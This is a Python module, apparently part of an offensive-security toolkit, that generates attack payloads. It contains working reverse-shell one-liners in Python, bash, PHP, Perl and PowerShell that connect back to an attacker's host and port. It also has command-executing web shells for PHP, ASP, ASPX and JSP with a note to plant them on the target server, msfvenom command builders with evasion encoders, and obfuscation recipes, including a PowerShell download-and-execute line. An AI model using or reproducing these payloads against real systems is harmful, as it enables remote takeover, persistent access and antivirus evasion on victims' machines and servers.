import json
import shlex
import tempfile
import logging
from typing import Optional

_logger = logging.getLogger(__name__)

PAYLOAD_TYPES = {
    "reverse_shell": {
        "description": "Reverse TCP shell — target connects back to attacker",
        "formats": ["elf", "exe", "py", "pl", "php", "asp", "jsp", "war", "ps1", "bash"],
    },
    "bind_shell": {
        "description": "Bind TCP shell — target listens, attacker connects",
        "formats": ["elf", "exe", "py", "pl", "php"],
    },
    "meterpreter": {
        "description": "Metasploit Meterpreter staged payload",
        "formats": ["elf", "exe", "ps1", "py"],
    },
    "web_shell": {
        "description": "Web-accessible command execution shell",
        "formats": ["php", "asp", "aspx", "jsp", "cfm", "pl"],
    },
    "staged": {
        "description": "Staged payload (small stager + separate stage)",
        "formats": ["elf", "exe", "ps1"],
    },
    "stageless": {
        "description": "Single-stage payload (all-in-one)",
        "formats": ["elf", "exe", "py", "ps1"],
    },
}

MSFVENOM_REVERSE_TEMPLATES = {
    "linux": "linux/x64/shell_reverse_tcp",
    "windows": "windows/x64/shell_reverse_tcp",
    "linux_meterp": "linux/x64/meterpreter/reverse_tcp",
    "windows_meterp": "windows/x64/meterpreter/reverse_tcp",
    "python": "python/shell_reverse_tcp",
    "php": "php/reverse_php",
    "asp": "windows/meterpreter/reverse_tcp",
    "jsp": "java/jsp_shell_reverse_tcp",
    "perl": "cmd/unix/reverse_perl",
    "powershell": "windows/x64/shell_reverse_tcp",
}

ENCODERS = {
    "x64/zutto_dekiru": "x64 Zutto Dekiru encoder (shikata ga nai variant for x64)",
    "x86/shikata_ga_nai": "x86 Shikata Ga Nai (polymorphic, most popular)",
    "x86/fnstenv_mov": "x86 FNSTENV/MOV (avoids socket-based detection)",
    "x64/xor": "x64 XOR encoder",
    "python/base64": "Python base64 payload encoding",
    "cmd/powershell_base64": "PowerShell base64 command encoding",
}

OBFUSCATION_TECHNIQUES = [
    {"name": "base64", "description": "Base64 encode the entire payload", "cmd": "base64 -w0 payload > encoded_payload"},
    {"name": "xor", "description": "XOR with single-byte key", "cmd": "python3 -c \"import sys; k=0xAB; sys.stdout.buffer.write(bytes(b^k for b in open('payload','rb').read()))\" > encoded_payload"},
    {"name": "invoke_obfuscation", "description": "PowerShell Invoke-Obfuscation for .ps1 payloads", "cmd": "powershell -Command \"IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/danielbohannon/Invoke-Obfuscation/master/Invoke-Obfuscation.ps1'); Invoke-Obfuscation\" 2>&1 | head -20"},
    {"name": "hex_escape", "description": "Escape payload as hex string for inline use", "cmd": "xxd -p payload | tr -d '\\n' > payload.hex"},
]


class PayloadGenerator:
    def __init__(self, lhost: str = "127.0.0.1", lport: int = 4444):
        self.lhost = lhost
        self.lport = lport

    def generate_msfvenom_cmd(self, platform: str = "linux", payload_type: str = "reverse_shell", format: str = "elf", encoder: str = "", iterations: int = 0) -> str:
        if platform in ("linux", "windows") and payload_type in ("reverse_shell", "meterpreter"):
            key = f"{platform}{'_meterp' if 'meterpreter' in payload_type else ''}"
            payload = MSFVENOM_REVERSE_TEMPLATES.get(key, MSFVENOM_REVERSE_TEMPLATES["linux"])
        else:
            payload = MSFVENOM_REVERSE_TEMPLATES.get(platform, MSFVENOM_REVERSE_TEMPLATES["linux"])
        cmd = f"msfvenom -p {payload} LHOST={self.lhost} LPORT={self.lport} -f {format}"
        if encoder:
            cmd += f" -e {encoder}"
        if iterations > 0:
            cmd += f" -i {iterations}"
        cmd += f" -o /tmp/payload_{format}"
        return cmd

    def generate_script_payload(self, lang: str = "python") -> str:
        if lang == "python":
            return f"""import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("{self.lhost}",{self.lport}))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
subprocess.call(["/bin/sh","-i"])
"""
        elif lang == "bash":
            return f"bash -i >& /dev/tcp/{self.lhost}/{self.lport} 0>&1"
        elif lang == "php":
            return f"php -r '$sock=fsockopen(\"{self.lhost}\",{self.lport});exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
        elif lang == "perl":
            return f"""perl -e 'use Socket;$i="{self.lhost}";$p={self.lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}}'"""
        elif lang == "powershell":
            return f"""powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$c=New-Object Net.Sockets.TCPClient('{self.lhost}',{self.lport});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{;$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1 | Out-String );$sb2=$sb + 'PS ' + (pwd).Path + '> ';$sbt=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length);$s.Flush()}};$c.Close()"""
        return f"# No payload template for {lang}"

    def generate_web_shell(self, lang: str = "php") -> str:
        if lang == "php":
            return '<?php system($_GET["cmd"]); ?>'
        elif lang == "asp":
            return '<% Response.Write(CreateObject("WScript.Shell").Exec(Request.QueryString("cmd")).StdOut.ReadAll()) %>'
        elif lang == "aspx":
            return '<%@ Page Language="C#" %><% Response.Write(System.Diagnostics.Process.Start(Request["cmd"]).StandardOutput.ReadToEnd()); %>'
        elif lang == "jsp":
            return '<%@page import="java.io.*"%><% String c=request.getParameter("cmd");Process p=Runtime.getRuntime().exec(c);BufferedReader r=new BufferedReader(new InputStreamReader(p.getInputStream()));String l;while((l=r.readLine())!=null){out.println(l);}%>'
        return f"// No web shell template for {lang}"


async def generate_payload(lhost: str, lport: int, platform: str = "linux", format: str = "elf", payload_type: str = "reverse_shell", encoder: str = "") -> str:
    from app.services.gated_exec import deprecated_action
    gen = PayloadGenerator(lhost, lport)
    cmd = gen.generate_msfvenom_cmd(platform, payload_type, format, encoder)
    dep = deprecated_action("msfvenom payload generation is not expressible as typed argv through the gate")
    return json.dumps({
        "command": cmd,
        "output": dep.stderr[:2000],
        "return_code": dep.return_code,
        "status": "deprecated",
        "payload_file": None,
    }, indent=2)


async def generate_reverse_shell_code(lhost: str, lport: int, lang: str = "python") -> str:
    gen = PayloadGenerator(lhost, lport)
    code = gen.generate_script_payload(lang)
    return json.dumps({
        "language": lang,
        "lhost": lhost,
        "lport": lport,
        "code": code,
    }, indent=2)


async def generate_web_shell(lang: str = "php") -> str:
    gen = PayloadGenerator()
    code = gen.generate_web_shell(lang)
    return json.dumps({
        "language": lang,
        "shell_code": code,
        "deploy_note": f"Save as {lang == 'php' and 'shell.php' or lang == 'asp' and 'shell.asp' or lang == 'aspx' and 'shell.aspx' or 'shell.' + lang} on the target web server",
    }, indent=2)


def list_payload_types() -> str:
    return json.dumps(PAYLOAD_TYPES, indent=2)


def list_encoders() -> str:
    return json.dumps(ENCODERS, indent=2)


def list_obfuscation_techniques() -> str:
    return json.dumps(OBFUSCATION_TECHNIQUES, indent=2)
